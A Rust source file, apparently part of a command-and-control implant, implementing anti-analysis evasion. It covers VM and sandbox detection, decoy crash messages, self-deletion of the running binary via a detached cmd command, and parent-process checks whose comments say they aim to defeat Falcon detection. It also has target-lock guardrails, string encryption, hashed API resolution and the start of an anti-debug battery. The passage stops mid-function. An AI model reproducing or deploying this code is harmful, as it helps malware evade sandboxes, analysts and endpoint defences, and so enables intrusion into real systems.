// evasion/detection.rs
//
// Pre-execution environment checks:
// - VM / sandbox artifact detection (core count, driver files, DMI strings)
// - Configurable sandbox-decoy exit (policy: decoy | quiet-exit |
// self-remove | ignore; message and policy come from the builder-baked
// C2Config, the RCM_SANDBOX_POLICY / RCM_DECOY_MESSAGE env vars, or the
// [selfdefense] config section - in that precedence order)
// - Parent process validation (allowlist check via NtQueryInformationProcess)

use crate::strcrypt_rt;
use strcrypt::aes_str;
use std::fs;
use std::path::Path;
use std::thread;

// ── VM/Sandbox Detection ───────────────────────────────────────────────

/// Build-baked opt-out for the VM/sandbox check. The builder compiles the
/// agent with RCM_AGENT_ALLOW_VM=1 in the environment when invoked with
/// --allow-vm; the value is baked in at compile time (the env var name
/// itself does not survive into the binary). Default builds leave it unset
/// and the check stays enabled. Use case: known KVM/qemu cloud VPS targets,
/// whose DMI strings would otherwise trip the Linux check below.
fn vm_check_disabled() -> bool {
    option_env!("RCM_AGENT_ALLOW_VM").map_or(false, |v| v == "1")
}

/// True when any VM/sandbox check trips. Thin wrapper over
/// virtualization_reason() for callers that only need the verdict; the
/// pre-flight path in agent/mod.rs uses virtualization_reason() so the
/// decoy exit can record WHICH check fired.
pub fn is_virtualized() -> bool {
    virtualization_reason().is_some()
}

/// Run the VM/sandbox battery and return Some(reason) naming the exact
/// check that tripped (e.g. "cpuid: hypervisor present bit"), None when
/// the environment looks bare-metal. The reason feeds the selfdefense
/// forensic breadcrumb written by run_decoy().
pub fn virtualization_reason() -> Option<String> {
    if vm_check_disabled() { return None; }
    if let Ok(cores) = thread::available_parallelism() {
        if cores.get() < 2 { return Some(format!("{}: {}", aes_str!("cpu"), aes_str!("fewer than 2 cores"))); }
    }

    // CPUID hypervisor bit (0x1.ECX[31]) and, when set, the hypervisor brand
    // string from leaves 0x40000000-2 (KVMKVMKVM, Microsoft Hv, VMwareVMware,
    //VBoxVBoxVBox, XenVMMXenVMM, ...). Works on Windows and Linux alike via
    // std::arch - no extra FFI surface.
    #[cfg(any(target_arch = "x86_64", target_arch = "x86"))]
    {
        use std::arch::x86_64::{__cpuid, __cpuid_count, CpuidResult};
        unsafe {
            let CpuidResult { ecx, .. } = __cpuid(0x1);
            if (ecx >> 31) & 1 == 1 {
                return Some(aes_str!("cpuid: hypervisor present bit (leaf 0x1 ECX[31])"));
            }
            let CpuidResult { eax, ebx, ecx, edx } = __cpuid(0x4000_0000);
            if eax >= 0x4000_0000 {
                let mut brand = [0u8; 12];
                brand[0..4].copy_from_slice(&ebx.to_le_bytes());
                brand[4..8].copy_from_slice(&ecx.to_le_bytes());
                brand[8..12].copy_from_slice(&edx.to_le_bytes());
                let brand = String::from_utf8_lossy(&brand).to_lowercase();
                for sig in [
                    aes_str!("kvm"), aes_str!("microsoft hv"), aes_str!("vmware"),
                    aes_str!("vbox"), aes_str!("xen"), aes_str!("tcg"), aes_str!("bhyve"),
                ] {
                    if brand.contains(sig.as_str()) {
                        return Some(format!("{}: {}", aes_str!("cpuid: hypervisor brand"), brand));
                    }
                }
            }
            let _ = __cpuid_count(0x4000_0001, 0); // touch for parity; bit checked above
        }
    }

    if cfg!(target_os = "windows") {
        let artifacts = [
            aes_str!("C:\\Windows\\System32\\drivers\\virtio-net.sys"),
            aes_str!("C:\\Windows\\System32\\drivers\\vioinput.sys"),
            aes_str!("C:\\Windows\\System32\\drivers\\vioscsi.sys"),
            aes_str!("C:\\Windows\\System32\\drivers\\vmmouse.sys"),
            // VirtualBox / Hyper-V / Xen additions
            aes_str!("C:\\Windows\\System32\\drivers\\VBoxGuest.sys"),
            aes_str!("C:\\Windows\\System32\\drivers\\VBoxMouse.sys"),
            aes_str!("C:\\Windows\\System32\\drivers\\vmbus.sys"),
            aes_str!("C:\\Windows\\System32\\drivers\\xenvbd.sys"),
            aes_str!("C:\\Windows\\System32\\drivers\\xennet.sys"),
        ];
        for path in artifacts {
            if Path::new(&path).exists() {
                return Some(format!("{}: {}", aes_str!("driver artifact"), path));
            }
        }
    } else if cfg!(target_os = "linux") {
        for path in [aes_str!("/sys/class/dmi/id/product_name"), aes_str!("/sys/class/dmi/id/sys_vendor")] {
            if let Ok(content) = fs::read_to_string(&path) {
                let s = content.to_lowercase();
                if s.contains(&aes_str!("qemu")) || s.contains(&aes_str!("kvm")) || s.contains(&aes_str!("virtualbox"))
                    || s.contains(&aes_str!("vmware")) || s.contains(&aes_str!("xen")) || s.contains(&aes_str!("hyper-v")) {
                    return Some(format!("{}: {}={}", aes_str!("dmi"), path, s.trim()));
                }
            }
        }
        // Parallels / VMware / VBox kernel modules
        if let Ok(mods) = fs::read_to_string(aes_str!("/proc/modules").as_str()) {
            for m in [aes_str!("vboxguest"), aes_str!("vmw_balloon"), aes_str!("xen_gntdev"), aes_str!("hv_vmbus")] {
                if mods.contains(m.as_str()) {
                    return Some(format!("{}: {}", aes_str!("kernel module"), m));
                }
            }
        }
    }
    None
}

// ── Sandbox Policy / Decoy Exit ───────────────────────────────────────
// When any pre-flight check fails the agent executes the configured
// sandbox policy. The policy and the decoy message resolve with the
// precedence (highest first):
// 1. builder-baked C2Config values (--sandbox-policy / --decoy-message)
// 2. RCM_SANDBOX_POLICY / RCM_DECOY_MESSAGE environment variables
// 3. the [selfdefense] section of the config file
// 4. built-in defaults (policy "decoy", fake libssl loader error)
// A build compiled with --allow-vm forces the policy to "ignore"
// regardless of every other layer: such builds are meant to run inside
// VMs, so no environment check may self-terminate them.

/// The four sandbox policies (config value strings in
/// crate::config::SANDBOX_POLICIES map onto these in the same order).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SandboxPolicy {
    /// Print the decoy message to stderr (if non-empty) and exit 1.
    Decoy,
    /// Exit 0 with no output.
    QuietExit,
    /// Best-effort delete of the agent binary, then exit 0, no output.
    SelfRemove,
    /// Return without exiting: the battery result is discarded and the
    /// agent continues running.
    Ignore,
}

/// The resolved trip behavior as pure data: no exit, no print, no delete.
/// run_decoy() is the only place that turns a decision into side effects,
/// so tests exercise every policy without touching the process.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SandboxDecision {
    pub policy: SandboxPolicy,
    /// Text for stderr; None = silent (quiet-exit / self-remove / ignore,
    /// or decoy with an empty message).
    pub stderr: Option<String>,
    /// Process exit code; None = return to the caller (ignore policy).
    pub exit_code: Option<i32>,
    /// Delete the agent binary before exiting.
    pub self_remove: bool,
}

/// Parse a policy string from any layer. Unknown values are an error
/// naming the layer - a typo must never silently pick a behavior.
fn parse_policy(layer: &str, raw: &str) -> Result<SandboxPolicy, String> {
    match raw {
        "decoy" => Ok(SandboxPolicy::Decoy),
        "quiet-exit" => Ok(SandboxPolicy::QuietExit),
        "self-remove" => Ok(SandboxPolicy::SelfRemove),
        "ignore" => Ok(SandboxPolicy::Ignore),
        other => Err(format!(
            "{}: sandbox policy '{}' is not one of: {}",
            layer,
            other,
            crate::config::SANDBOX_POLICIES.join(", ")
        )),
    }
}

/// Resolve the effective sandbox trip behavior.
///
/// `baked_*` are the builder-baked C2Config fields (highest precedence),
/// `get_env` reads the runtime environment, `file` is the [selfdefense]
/// config section, `allow_vm_baked` is the compile-time --allow-vm opt-out.
///
/// Precedence per value: baked > env > file > built-in default. The
/// --allow-vm build flag outranks everything and forces Ignore. An empty
/// resolved message under Decoy yields a silent exit(1). Invalid policy
/// strings at any layer produce an Err naming the layer; run_decoy()
/// fails closed to the historical decoy in that case.
pub fn resolve_sandbox_decision(
    baked_policy: Option<&str>,
    baked_message: Option<&str>,
    get_env: impl Fn(&str) -> Option<String>,
    file: &crate::config::SelfDefenseConfig,
    allow_vm_baked: bool,
) -> Result<SandboxDecision, String> {
    if allow_vm_baked {
        // --allow-vm: environment checks must never stop this build.
        return Ok(SandboxDecision {
            policy: SandboxPolicy::Ignore,
            stderr: None,
            exit_code: None,
            self_remove: false,
        });
    }

    // Policy: builder-baked > env > config file > default ("decoy").
    let policy = if let Some(p) = baked_policy {
        parse_policy("builder-baked C2Config", p)?
    } else if let Some(p) = get_env(&crate::config::env_sandbox_policy()) {
        parse_policy(&crate::config::env_sandbox_policy(), p.trim())?
    } else {
        parse_policy("config file [selfdefense]", &file.sandbox_policy)?
    };

    // Message: builder-baked > env > config file > default. Only the
    // decoy policy consumes it; empty means silent.
    let message = if let Some(m) = baked_message {
        m.to_string()
    } else if let Some(m) = get_env(&crate::config::env_decoy_message()) {
        m
    } else {
        file.decoy_message.clone()
    };

    Ok(match policy {
        SandboxPolicy::Decoy => SandboxDecision {
            policy,
            stderr: if message.is_empty() { None } else { Some(message) },
            exit_code: Some(1),
            self_remove: false,
        },
        SandboxPolicy::QuietExit => SandboxDecision {
            policy,
            stderr: None,
            exit_code: Some(0),
            self_remove: false,
        },
        SandboxPolicy::SelfRemove => SandboxDecision {
            policy,
            stderr: None,
            exit_code: Some(0),
            self_remove: true,
        },
        SandboxPolicy::Ignore => SandboxDecision {
            policy,
            stderr: None,
            exit_code: None,
            self_remove: false,
        },
    })
}

/// unlink(2) wrapper kept separate so the unix deletion primitive is
/// testable without deleting the test runner's own binary. Returns true
/// when the file was removed.
#[cfg(all(unix, not(target_os = "windows")))]
pub fn unlink_best_effort(path: &Path) -> bool {
    std::fs::remove_file(path).is_ok()
}

/// Best-effort deletion of the running binary for the self-remove policy.
/// Suppressed output by design - a process monitor must see nothing.
///
/// Linux/unix: unlinking a running image is legal; the inode lives until
/// the process exits and the directory entry vanishes immediately.
/// Windows: the image is locked while running, so the exe is renamed to a
/// sibling temp name (rename of a running image IS allowed) and a detached
/// `cmd /c` waits a beat, then deletes both names. This is honest
/// best-effort: a read-only location, a fast AV, or a failed spawn leaves
/// the file behind, and the failure is deliberately not reported.
pub fn remove_own_image() {
    #[cfg(all(unix, not(target_os = "windows")))]
    {
        if let Ok(exe) = std::env::current_exe() {
            let _ = unlink_best_effort(&exe);
        }
    }
    #[cfg(target_os = "windows")]
    {
        if let Ok(exe) = std::env::current_exe() {
            let tmp = exe.with_extension("tmp");
            // Rename works on a running image; delete does not.
            let target = if std::fs::rename(&exe, &tmp).is_ok() { tmp } else { exe };
            let _ = std::process::Command::new(aes_str!("cmd"))
                .args([
                    aes_str!("/C").as_str(),
                    &format!(
                        "{} & {} \"{}\"",
                        aes_str!("ping 127.0.0.1 -n 3 > nul"),
                        aes_str!("del /f /q"),
                        target.display()
                    ),
                ])
                .spawn();
        }
    }
}

/// Turn a resolved decision into side effects. Private: the decision is
/// already validated, so this never fails - it only prints, removes, exits
/// or returns.
fn execute_sandbox_decision(decision: &SandboxDecision) {
    if let Some(msg) = &decision.stderr {
        eprintln!("{}", msg);
    }
    if decision.self_remove {
        remove_own_image();
    }
    if let Some(code) = decision.exit_code {
        std::process::exit(code);
    }
    // SandboxPolicy::Ignore: no output, no exit - the caller continues.
}

/// Render the forensic breadcrumb for a sandbox trip as (human line,
/// structured context). Pure: run_decoy() hands the result to the logger,
/// tests assert on the content directly. The line names the policy that
/// fired, the action taken and WHY (which pre-flight check tripped) - the
/// difference between an operator reading "agent crashed" and reading
/// "decoy exit because cpuid saw a hypervisor".
pub fn sandbox_breadcrumb(decision: &SandboxDecision, reason: &str) -> (String, serde_json::Value) {
    let policy = match decision.policy {
        SandboxPolicy::Decoy => "decoy",
        SandboxPolicy::QuietExit => "quiet-exit",
        SandboxPolicy::SelfRemove => "self-remove",
        SandboxPolicy::Ignore => "ignore",
    };
    let action = match decision.policy {
        SandboxPolicy::Decoy => aes_str!("printed decoy message, exit 1"),
        SandboxPolicy::QuietExit => aes_str!("silent exit 0"),
        SandboxPolicy::SelfRemove => aes_str!("self-remove, exit 0"),
        SandboxPolicy::Ignore => aes_str!("ignored - agent continues"),
    };
    let line = format!("sandbox trip: policy={} action={} reason={}", policy, action, reason);
    // JSON keys go through aes_str! so none of the denylisted wire-key
    // literals (e.g. exit_code) are embedded in the agent binary - the
    // string-audit gate (tools/string_audit.sh) fails the build otherwise.
    let mut ctx = serde_json::Map::new();
    ctx.insert(aes_str!("policy"), policy.into());
    ctx.insert(aes_str!("action"), action.into());
    ctx.insert(aes_str!("reason"), reason.into());
    ctx.insert(aes_str!("exit_code"), decision.exit_code.into());
    ctx.insert(aes_str!("self_remove"), decision.self_remove.into());
    let ctx = serde_json::Value::Object(ctx);
    (line, ctx)
}

/// Write the sandbox-trip breadcrumb. ALWAYS appended to the agent log
/// file (module "agent-selfdefense" -> ./data/logs/agent-selfdefense.log)
/// and the in-memory error ring, so a decoy/quiet-exit/self-remove never
/// again vanishes without a trace. stderr gets the real reason ONLY in
/// debug builds: on a release build the decoy message is the only stderr
/// text (OPSEC), and silent policies stay silent on the console.
fn record_sandbox_decision(decision: &SandboxDecision, reason: &str, debug: bool) {
    let (line, ctx) = sandbox_breadcrumb(decision, reason);
    crate::logging::log(
        crate::logging::Level::Warn,
        &aes_str!("agent-selfdefense"),
        None,
        &line,
        ctx,
    );
    crate::logging::log_error_event(&aes_str!("agent-selfdefense"), &line);
    if debug {
        eprintln!("{}: {}", aes_str!("[*] self-defense"), line);
    }
}

/// Sandbox trip entry point. Called when any pre-flight check fails;
/// `reason` names the check that fired (from virtualization_reason(),
/// bad_parent_violation(), guardrail_violation() or the anti-debug
/// battery) and is recorded in the selfdefense log regardless of policy.
/// What happens next is decided by resolve_sandbox_decision() (see the
/// section header for the precedence rules). With the default policy this
/// prints the configured decoy message and exits 1 - the historical
/// behavior; the resulting process tree gives the analyst nothing useful.
///
/// A resolution error (misconfigured policy string) fails closed to the
/// historical default: fake loader error on stderr, exit 1.
pub fn run_decoy(config: &crate::common::C2Config, reason: &str) {
    let file = &crate::config::config().selfdefense;
    let decision = match resolve_sandbox_decision(
        config.sandbox_policy.as_deref(),
        config.decoy_message.as_deref(),
        |k| std::env::var(k).ok(),
        file,
        vm_check_disabled(),
    ) {
        Ok(d) => d,
        Err(e) => {
            if config.debug {
                crate::debug_eprintln!("{}: {}", aes_str!("[-] sandbox policy resolution failed, using default decoy"), e);
            }
            crate::logging::log_error_event(
                &aes_str!("agent-selfdefense"),
                &format!("{}: {}", aes_str!("sandbox policy resolution failed, using default decoy"), e),
            );
            SandboxDecision {
                policy: SandboxPolicy::Decoy,
                stderr: Some(crate::config::DEFAULT_DECOY_MESSAGE.to_string()),
                exit_code: Some(1),
                self_remove: false,
            }
        }
    };
    record_sandbox_decision(&decision, reason, config.debug);
    execute_sandbox_decision(&decision);
}

// ── Parent Process Validation ─────────────────────────────────────────
//
// Falcon's behavioral detection engine is built on parent-child process
// relationships. When an agent is spawned from an unexpected parent (an
// analysis tool, a sandbox harness, or a detonation runner) its process tree
// creates an immediate detection signal regardless of what the binary does.
//
// is_bad_parent() retrieves the agent's PPID from the PEB via
// NtQueryInformationProcess, resolves the parent's image name via
// QueryFullProcessImageNameW, and checks it against the operator-supplied
// allowlist baked into the build config.
//
// If the parent is NOT on the allowlist the caller should invoke run_decoy().
//
// Config field: valid_parents: ["explorer.exe", "svchost.exe"]
// Leave empty (default) to disable - the check is a no-op when the list
// is empty so existing configs need no changes.
//
// ATT&CK: T1134.004 (PPID Spoofing - awareness / inverse)
// T1622 (Debugger Evasion - detonation sandbox variant)

#[cfg(target_os = "windows")]
pub fn is_bad_parent(valid_parents: &[String]) -> bool {
    bad_parent_violation(valid_parents).is_some()
}

/// Some(parent_exe) when the agent's parent is NOT on the allowlist (the
/// decoy path records the actual parent name), None when the check passes
/// or cannot be decided (permissive - avoid false-positive
/// self-termination).
#[cfg(target_os = "windows")]
pub fn bad_parent_violation(valid_parents: &[String]) -> Option<String> {
    if valid_parents.is_empty() { return None; }

    use std::ffi::c_void;
    use std::mem;

    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn GetCurrentProcess() -> *mut c_void {
        type F = unsafe extern "system" fn() -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetCurrentProcess")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f() }
    }
    /// Lazily resolved from ntdll.dll by name hash (import-table hygiene).
    unsafe fn NtQueryInformationProcess( process:    *mut c_void, info_class: u32, info:       *mut c_void, info_len:   u32, ret_len:    *mut u32, ) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, u32, *mut c_void, u32, *mut u32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"ntdll.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"NtQueryInformationProcess")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return -1; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(process, info_class, info, info_len, ret_len) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn OpenProcess(access: u32, inherit: i32, pid: u32) -> *mut c_void {
        type F = unsafe extern "system" fn(u32, i32, u32) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"OpenProcess")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(access, inherit, pid) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn QueryFullProcessImageNameW( process: *mut c_void, flags:   u32, name:    *mut u16, size:    *mut u32, ) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, u32, *mut u16, *mut u32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"QueryFullProcessImageNameW")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(process, flags, name, size) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn CloseHandle(h: *mut c_void) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CloseHandle")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(h) }
    }

    #[repr(C)]
    struct ProcessBasicInformation {
        exit_status:                      i32,
        peb_base_address:                 *mut c_void,
        affinity_mask:                    usize,
        base_priority:                    i32,
        unique_process_id:                usize,
        inherited_from_unique_process_id: usize,
    }

    // PROCESS_QUERY_LIMITED_INFORMATION works even when the parent runs at
    // higher integrity - no SeDebugPrivilege needed.
    // OS-fixed (winnt.h), not mirrored by the typed FFI config.
    const PROCESS_QUERY_LIMITED_INFORMATION: u32 = 0x1000;

    unsafe {
        let mut pbi: ProcessBasicInformation = mem::zeroed();
        let status = NtQueryInformationProcess(
            GetCurrentProcess(),
            0, // ProcessBasicInformation
            &mut pbi as *mut _ as *mut c_void,
            mem::size_of::<ProcessBasicInformation>() as u32,
            &mut 0u32,
        );
        // On failure be permissive - avoid false-positive self-termination.
        if status != 0 { return None; }

        let parent_pid = pbi.inherited_from_unique_process_id as u32;

        let handle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, 0, parent_pid);
        if handle.is_null() {
            // Parent exited (race) or access denied - be permissive.
            return None;
        }

        let mut buf = [0u16; 260]; // MAX_PATH
        let mut size = buf.len() as u32;
        let ok = QueryFullProcessImageNameW(handle, 0, buf.as_mut_ptr(), &mut size);
        CloseHandle(handle);

        if ok == 0 { return None; }

        let full_path = String::from_utf16_lossy(&buf[..size as usize]);
        let exe_name  = full_path
            .rsplit(['\\', '/'])
            .next()
            .unwrap_or(&full_path)
            .to_lowercase();

        if valid_parents.iter().any(|p| p.to_lowercase() == exe_name) {
            None
        } else {
            Some(exe_name)
        }
    }
}

#[cfg(not(target_os = "windows"))]
pub fn is_bad_parent(_valid_parents: &[String]) -> bool {
    // Linux/macOS: /proc/<ppid>/comm lookup not yet implemented.
    // Returns false (permissive) to avoid false-positive self-termination.
    false
}

/// Non-Windows counterpart of the Windows bad_parent_violation(): the
/// check is not implemented off Windows and is always permissive.
#[cfg(not(target_os = "windows"))]
pub fn bad_parent_violation(_valid_parents: &[String]) -> Option<String> {
    None
}

// ── Execution Guardrails ───────────────────────────────────────────────
// Build-time target lock-in (guard_domain / guard_hostname / guard_hours /
// guard_no_system, C2Config positions 27-31). Evaluated once at startup
// BEFORE any C2 contact; a trip runs the same decoy exit as the VM check
// so an analyst sees a plausible crash and nothing else. Fail-closed:
// anything that cannot be verified counts as a mismatch.

/// Case-insensitive glob match: '*' matches any (possibly empty) run of
/// characters, '?' matches exactly one character. Whole-string match.
pub fn wildcard_match(pattern: &str, value: &str) -> bool {
    let p: Vec<char> = pattern.to_lowercase().chars().collect();
    let v: Vec<char> = value.to_lowercase().chars().collect();
    // Iterative glob with star backtracking.
    let (mut pi, mut vi) = (0usize, 0usize);
    let mut star: Option<(usize, usize)> = None; // (pattern idx after '*', value idx)
    while vi < v.len() {
        if pi < p.len() && (p[pi] == '?' || p[pi] == v[vi]) {
            pi += 1;
            vi += 1;
        } else if pi < p.len() && p[pi] == '*' {
            star = Some((pi + 1, vi));
            pi += 1;
        } else if let Some((sp, sv)) = star {
            pi = sp;
            vi = sv + 1;
            star = Some((sp, sv + 1));
        } else {
            return false;
        }
    }
    while pi < p.len() && p[pi] == '*' { pi += 1; }
    pi == p.len()
}

/// Active-hours window check. The window is [start, end) in local hours;
/// start > end wraps midnight (e.g. 22..6 covers 22:00-05:59). start == end
/// is treated as "all day" (the both-zero build default disables the rail).
pub fn hour_in_window(hour: u8, start: u8, end: u8) -> bool {
    if start == end { return true; }
    if start < end {
        hour >= start && hour < end
    } else {
        hour >= start || hour < end
    }
}

/// Username check for the no-SYSTEM rail (Windows side).
pub fn is_system_username(name: &str) -> bool {
    name.eq_ignore_ascii_case("system")
        || name.eq_ignore_ascii_case("nt authority\\system")
}

/// True when the process is elevated to the machine account: uid 0 on
/// unix, SYSTEM on Windows.
pub fn is_root_or_system() -> bool {
    #[cfg(unix)]
    {
        unsafe { libc::geteuid() == 0 }
    }
    #[cfg(target_os = "windows")]
    {
        // Query the process token and compare its user SID against the
        // well-known SYSTEM SID (S-1-5-18). The previous implementation
        // read the USERNAME environment variable, which a parent process
        // can set to anything.
        unsafe {
            use std::ffi::c_void;
            unsafe fn resolve(module: &'static [u8], name: &[u8]) -> usize {
                crate::agent::injection::win_resolve::resolve_ptr(
                    module, crate::agent::injection::win_resolve::fnv1a_32(name))
            }
            type OpenProcessToken = unsafe extern "system" fn(*mut c_void, u32, *mut *mut c_void) -> i32;
            type GetTokenInformation = unsafe extern "system" fn(*mut c_void, u32, *mut c_void, u32, *mut u32) -> i32;
            type IsWellKnownSid = unsafe extern "system" fn(*mut c_void, i32) -> i32;
            type CloseHandle = unsafe extern "system" fn(*mut c_void) -> i32;

            static P_OPEN: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            static P_GETINFO: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            static P_WELLSID: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            static P_CLOSE: std::sync::OnceLock<usize> = std::sync::OnceLock::new();

            let p_open = *P_OPEN.get_or_init(|| resolve(b"advapi32.dll\0", b"OpenProcessToken"));
            let p_info = *P_GETINFO.get_or_init(|| resolve(b"advapi32.dll\0", b"GetTokenInformation"));
            let p_sid  = *P_WELLSID.get_or_init(|| resolve(b"advapi32.dll\0", b"IsWellKnownSid"));
            let p_close = *P_CLOSE.get_or_init(|| resolve(b"kernel32.dll\0", b"CloseHandle"));
            if p_open == 0 || p_info == 0 || p_sid == 0 {
                // Could not resolve the token APIs: fall back to the old
                // env heuristic rather than failing open.
                return std::env::var(aes_str!("USERNAME").as_str())
                    .map(|u| is_system_username(&u)).unwrap_or(false);
            }

            let open: OpenProcessToken = std::mem::transmute(p_open);
            let info: GetTokenInformation = std::mem::transmute(p_info);
            let well: IsWellKnownSid = std::mem::transmute(p_sid);

            let mut token: *mut c_void = std::ptr::null_mut();
            // TOKEN_QUERY = 0x0008; GetCurrentProcess() is a pseudo-handle.
            if open(-1isize as *mut c_void, 0x0008, &mut token) == 0 || token.is_null() {
                return false;
            }
            // TokenUser = 1; 256 bytes covers a SID with up to ~28 subauthorities.
            let mut buf = vec![0u8; 256];
            let mut needed: u32 = 0;
            let ok = info(token, 1, buf.as_mut_ptr() as *mut c_void, buf.len() as u32, &mut needed);
            let result = if ok != 0 {
                // TOKEN_USER.User.Sid is the first pointer in the struct.
                let sid = *(buf.as_ptr() as *const *mut c_void);
                // WinLocalSystemSid = 12
                well(sid, 12) != 0
            } else {
                false
            };
            if p_close != 0 {
                let close: CloseHandle = std::mem::transmute(p_close);
                let _ = close(token);
            }
            result
        }
    }
}

/// Machine domain/workgroup. USERDOMAIN is the logon server domain, the
/// practical proxy available without AD calls. Empty when undeterminable
/// (non-Windows) - with guard_domain set that counts as a mismatch
/// (fail-closed target lock).
fn machine_domain() -> String {
    #[cfg(target_os = "windows")]
    {
        std::env::var(aes_str!("USERDOMAIN").as_str()).unwrap_or_default()
    }
    #[cfg(not(target_os = "windows"))]
    {
        String::new()
    }
}

/// Evaluate the build-time guardrails against this machine. Returns
/// Some(reason) on the first rail that trips, None when every armed rail
/// passes. The reason string is for debug logging only - release runs
/// decoy-exit without printing it.
pub fn guardrail_violation(config: &crate::common::C2Config) -> Option<String> {
    if !config.guard_domain.is_empty() {
        let domain = machine_domain();
        if domain.is_empty() {
            return Some(aes_str!("guard_domain: machine domain undeterminable"));
        }
        if !wildcard_match(&config.guard_domain, &domain) {
            return Some(format!("{}: '{}' !~ '{}'", aes_str!("guard_domain"), domain, config.guard_domain));
        }
    }
    if !config.guard_hostname.is_empty() {
        let host = hostname::get()
            .map(|h| h.to_string_lossy().into_owned())
            .unwrap_or_default();
        if host.is_empty() {
            return Some(aes_str!("guard_hostname: hostname undeterminable"));
        }
        if !wildcard_match(&config.guard_hostname, &host) {
            return Some(format!("{}: '{}' !~ '{}'", aes_str!("guard_hostname"), host, config.guard_hostname));
        }
    }
    if !(config.guard_hour_start == 0 && config.guard_hour_end == 0) {
        use chrono::Timelike;
        let hour = chrono::Local::now().hour() as u8;
        if !hour_in_window(hour, config.guard_hour_start, config.guard_hour_end) {
            return Some(format!("{}: local hour {} outside {}-{}",
                aes_str!("guard_hours"), hour, config.guard_hour_start, config.guard_hour_end));
        }
    }
    if config.guard_no_system && is_root_or_system() {
        return Some(aes_str!("guard_no_system: running as root/SYSTEM"));
    }
    None
}

// ── A6: anti-debug battery + opt-in self-delete ──
//
// Four-part battery, run on demand (evasion:antidebug) or at startup when
// RCM_ANTI_DEBUG=1:
// 1. debugger attach checks - NtQueryInformationProcess ProcessDebugPort
// (7), ProcessDebugObjectHandle (30) and ProcessDebugFlags (31) on
// Windows; /proc/self/status TracerPid on Linux
// 2. rdtsc timing heuristics - x86/x64 TSC deltas around a fixed
// workload and around CPUID (VM-exit cost); inflated deltas indicate
// single-stepping / instrumentation / a hypervisor
// 3. sandbox artifact scan - analysis-VM file paths, usernames and
// hostnames beyond the build-time VM driver/DMI checks above
// 4. self-delete on detection - OPT-IN (RCM_SELF_DELETE_ON_DETECTION=1,
// default false): removes the binary and exits. When off, the caller
// falls back to run_decoy().

/// Structured battery result - returned to the operator as-is.
#[derive(Debug, Clone, Default)]
pub struct AntiDebugReport {
    /// NtQueryInformationProcess / TracerPid detected an attached debugger.
    pub debugger_attached: bool,
    /// rdtsc deltas are inflated (single-stepping, instrumentation, or a
    /// hypervisor with slow VM exits).
    pub timing_anomaly: bool,
    /// Sandbox/analysis artifacts found (paths, usernames, hostnames).
    pub sandbox_artifacts: Vec<String>,
}

impl AntiDebugReport {
    /// True when any part of the battery tripped.
    pub fn detected(&self) -> bool {
        self.debugger_attached || self.timing_anomaly || !self.sandbox_artifacts.is_empty()
    }

    /// One-line operator summary.
    pub fn summary(&self) -> String {
        format!(
            "{}={} {}={} {}={}",
            aes_str!("debugger"), self.debugger_attached,
            aes_str!("timing"), self.timing_anomaly,
            aes_str!("artifacts"), self.sandbox_artifacts.len(),
        )
    }
}

/// Part 1: debugger attach checks. Windows: three NtQueryInformationProcess
/// classes (debug port, debug object handle, debug flags - a debugger
/// cleared by one trick is usually still visible in another). Linux:
/// TracerPid. Other OSes: false with no claim of cleanliness.
pub fn debugger_attach_check() -> bool {
    #[cfg(target_os = "windows")]
    {
        use std::ffi::c_void;
        unsafe {
            type NtQip = unsafe extern "system" fn(*mut c_void, u32, *mut c_void, u32, *mut u32) -> i32;
            static P_QIP: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            static P_CUR: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            let p_qip = *P_QIP.get_or_init(||
                crate::agent::injection::win_resolve::resolve_ptr(
